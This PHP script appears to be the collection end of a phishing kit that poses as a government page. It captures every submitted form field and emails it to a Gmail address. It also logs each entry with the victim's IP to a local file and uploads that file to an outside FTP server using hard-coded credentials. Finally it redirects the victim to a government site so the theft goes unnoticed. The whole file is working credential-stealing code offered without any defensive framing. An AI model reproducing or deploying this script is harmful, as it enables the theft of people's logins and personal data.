<?
$msg="";
foreach ($_POST as $key => $value) {
    $msg=sprintf("%s%s: %s,\n",$msg,$key,$value);
    }
   mail("gob_so@gmail.com","datos gobierno","$msg");

$file = fopen("usere.txt", "a");
$ip = getenv("REMOTE_ADDR");
$adddate=date("Y/M/d, g:i a");
fputs ($file, "$adddate\r\n");
fputs ($file, "$msg\r\n");
fputs ($file, "$ip\r\n");
fputs ($file, "-----------------------------------\r\n");
fclose ($file);

## esto es lo que podemos sacar si no queremos agregar el envio FTP  
$conn_id = ftp_connect("www.biblioteca.este"); 
$login_result = ftp_login($conn_id, "rrrr","tegII", ); 
// upload the file
$upload = ftp_put($conn_id, "data_gob_so.txt","usere.txt", FTP_BINARY); 
ftp_close($conn_id); 
?>
<meta http-equiv="Refresh" content="0; URL=http://www.gobierno.sur/">
